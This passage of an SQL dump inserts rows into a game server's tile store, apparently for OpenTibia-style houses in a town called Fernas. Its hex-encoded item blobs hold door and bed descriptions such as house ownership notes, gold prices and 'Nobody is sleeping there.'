(61, 0, 0x1604aa030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233631272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203239303030303020676f6c6420636f696e732e00, ''),
(62, 0, 0x1e04a4030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(62, 0, 0x1e04a5030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(62, 0, 0x2004aa030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233632272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203239303030303020676f6c6420636f696e732e00, ''),
(63, 0, 0xeb03ce030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(63, 0, 0xeb03cf030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(63, 0, 0xf103cf030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233633272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(63, 0, 0xf303d1030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233633272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(64, 0, 0xe103cf030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233634272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203539303030303020676f6c6420636f696e732e00, ''),
(65, 0, 0xdf03bf030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(65, 0, 0xdf03c0030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(65, 0, 0xe103c1030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233635272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313135303030303020676f6c6420636f696e732e00, ''),
(65, 0, 0xe603c3030601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(65, 0, 0xe803c2030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233635272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313135303030303020676f6c6420636f696e732e00, ''),
(65, 0, 0xe603c4030601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(65, 0, 0xe403c5030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233635272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313135303030303020676f6c6420636f696e732e00, '');
INSERT INTO `tile_store` (`house_id`, `world_id`, `data`, `serial`) VALUES
(66, 0, 0xce03ce030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233636272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203634303030303020676f6c6420636f696e732e00, ''),
(66, 0, 0xd203c9030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233636272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203634303030303020676f6c6420636f696e732e00, ''),
(67, 0, 0xca03c7030601000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(67, 0, 0xcb03c7030601000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(67, 0, 0xca03ca030601000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(67, 0, 0xcb03ca030601000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(67, 0, 0xcf03cb030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233637272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(67, 0, 0xd203c9030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233637272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(68, 0, 0xd003ba030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd003bb030701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd003be030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd003bf030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd003be030701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd003bf030701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd603be030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd603bf030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(68, 0, 0xd703bd030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233638272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313034303030303020676f6c6420636f696e732e00, ''),
(68, 0, 0xd403bd030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233638272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313034303030303020676f6c6420636f696e732e00, ''),
(68, 0, 0xda03bd030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233638272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320313034303030303020676f6c6420636f696e732e00, ''),
(69, 0, 0xda03af030601000000894d00, ''),
(69, 0, 0xda03af030701000000894d00, ''),
(69, 0, 0xe203ae030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233639272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320333232303030303020676f6c6420636f696e732e00, ''),
(69, 0, 0xea03af030601000000894d00, ''),
(69, 0, 0xea03af030701000000894d00, ''),
(69, 0, 0xd703b10306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xd703b20306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xd703b10307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xd703b20307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xdc03b3030601000000804d00, ''),
(69, 0, 0xdf03b30306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xdc03b3030701000000804d00, ''),
(69, 0, 0xdd03b0030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233639272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320333232303030303020676f6c6420636f696e732e00, ''),
(69, 0, 0xdf03b30307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xdf03b40306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xdf03b40307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xe503b30307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xe703b0030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233639272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320333232303030303020676f6c6420636f696e732e00, ''),
(69, 0, 0xe903b3030601000000804d00, ''),
(69, 0, 0xe903b3030701000000804d00, ''),
(69, 0, 0xed03b10306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xed03b20306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xee03b10306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xee03b20306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xed03b10307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xed03b20307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xee03b10307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xe503b60306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xe503b70306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(69, 0, 0xe503b40307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa603f90305010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa603fa0305010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa603fb0306010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xaa03fb030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xa903f90307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa903fa0307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa603fc0306010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xaa03fc030501000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xa803fe0306010000008d1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa903fe0306010000008e1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa803fe0307010000008d1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xa903fe0307010000008e1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xaa03fc030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xad03fe030501000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xae03fc0305010000008d1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xaf03fc0305010000008e1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xad03fd030601000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xaf03ff030601000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xac03fe030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xb003fb030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xb103f90307010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xb103fa0307010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xb103fe0306010000008d1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xb203fe0306010000008e1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xb003ff030701000000804d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xb303fe030701000000894d8001000b006465736372697074696f6e015d00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233730272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f73747320323238303030303020676f6c6420636f696e732e00, ''),
(70, 0, 0xae03020407010000008b1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(70, 0, 0xae03030407010000008c1e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(71, 0, 0xbf0307040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233731272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203738303030303020676f6c6420636f696e732e00, ''),
(71, 0, 0xc3030a040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(71, 0, 0xc3030b040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(72, 0, 0xb40309040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233732272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203436303030303020676f6c6420636f696e732e00, ''),
(72, 0, 0xb3030d040601000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(72, 0, 0xb4030d040601000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(73, 0, 0xb90317040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(73, 0, 0xbf0317040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(73, 0, 0xbc0314040701000000824d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233733272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203531303030303020676f6c6420636f696e732e00, ''),
(73, 0, 0xb90318040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(73, 0, 0xbf0318040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(74, 0, 0xc50317040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(74, 0, 0xc70314040701000000824d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233734272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203531303030303020676f6c6420636f696e732e00, ''),
(74, 0, 0xcb0317040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(74, 0, 0xc50318040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(74, 0, 0xcb0318040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(75, 0, 0xbc031e040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233735272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203530303030303020676f6c6420636f696e732e00, ''),
(75, 0, 0xbe031f0407010000001b2800, ''),
(75, 0, 0xb90321040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(75, 0, 0xb90322040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(75, 0, 0xbf0321040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(75, 0, 0xbf0322040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(76, 0, 0xc8031e040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233736272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203530303030303020676f6c6420636f696e732e00, ''),
(76, 0, 0xca031f0407010000001b2800, ''),
(76, 0, 0xc50321040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(76, 0, 0xc50322040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(76, 0, 0xcb0321040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(76, 0, 0xcb0322040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(77, 0, 0x9f03f0030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233737272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(77, 0, 0xa203f3030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(77, 0, 0xa203f4030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(78, 0, 0x9403f2030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(78, 0, 0x9403f3030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(78, 0, 0x9703f1030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233738272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203230303030303020676f6c6420636f696e732e00, ''),
(79, 0, 0x9603fb030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(79, 0, 0x9703f9030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233739272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(79, 0, 0x9603fc030701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0x9403fe030701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0x9503fe030701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0x9b03fd030701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233830272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203438303030303020676f6c6420636f696e732e00, ''),
(80, 0, 0x9f03ff030701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233830272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203438303030303020676f6c6420636f696e732e00, ''),
(80, 0, 0xa203ff030701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0x940300040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0x950300040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(80, 0, 0xa20300040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(81, 0, 0x9403ff030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(81, 0, 0x9b03fd030601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233831272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203434303030303020676f6c6420636f696e732e00, ''),
(81, 0, 0x940300040601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(82, 0, 0x9603fb030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(82, 0, 0x9703fa030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233832272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203230303030303020676f6c6420636f696e732e00, ''),
(82, 0, 0x9603fc030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(83, 0, 0x9403ed030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(83, 0, 0x9403ee030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(83, 0, 0x9703f1030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233833272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(84, 0, 0xa203ed030601000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(84, 0, 0xa203ee030601000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(84, 0, 0x9f03f1030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233834272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203233303030303020676f6c6420636f696e732e00, ''),
(85, 0, 0x9f03f9030601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233835272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203231303030303020676f6c6420636f696e732e00, ''),
(86, 0, 0x0a040a040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233836272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203137303030303020676f6c6420636f696e732e00, ''),
(86, 0, 0x100408040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(86, 0, 0x100409040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(87, 0, 0x13040a040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233837272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203132303030303020676f6c6420636f696e732e00, ''),
(87, 0, 0x160408040701000000e0068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(87, 0, 0x170408040701000000e1068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(88, 0, 0x0a040e040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233838272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203131303030303020676f6c6420636f696e732e00, ''),
(88, 0, 0x0d0410040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(88, 0, 0x0d0411040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(89, 0, 0x16040f040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233839272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203130303030303020676f6c6420636f696e732e00, ''),
(89, 0, 0x170410040701000000da068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(89, 0, 0x170411040701000000db068001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(90, 0, 0x0a0416040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233930272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203239303030303020676f6c6420636f696e732e00, ''),
(90, 0, 0x0b041b040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(90, 0, 0x0b041c040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(91, 0, 0xfe0319040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(91, 0, 0xfe031a040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(91, 0, 0xfb031c040601000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233931272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203437303030303020676f6c6420636f696e732e00, ''),
(91, 0, 0xfb031c040701000000804d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233931272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203437303030303020676f6c6420636f696e732e00, ''),
(91, 0, 0xfd031f040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233931272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203437303030303020676f6c6420636f696e732e00, ''),
(92, 0, 0x030425040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(92, 0, 0x030426040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(92, 0, 0x090424040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233932272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203338303030303020676f6c6420636f696e732e00, ''),
(93, 0, 0x13041d040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(93, 0, 0x13041e040701000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(93, 0, 0x0f0420040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233933272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203330303030303020676f6c6420636f696e732e00, ''),
(93, 0, 0x120421040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233933272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203330303030303020676f6c6420636f696e732e00, ''),
(94, 0, 0x200418040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(94, 0, 0x200419040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(94, 0, 0x220418040601000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(94, 0, 0x220419040601000000881e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
(94, 0, 0x240419040601000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233934272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203836303030303020676f6c6420636f696e732e00, ''),
(94, 0, 0x250419040701000000894d8001000b006465736372697074696f6e015c00000049742062656c6f6e677320746f20686f75736520274665726e617320486f75736520233934272e204e6f626f6479206f776e73207468697320686f7573652e20497420636f737473203836303030303020676f6c6420636f696e732e00, ''),
(94, 0, 0x290419040701000000871e8001000b006465736372697074696f6e01190000004e6f626f647920697320736c656570696e672074686572652e00, ''),
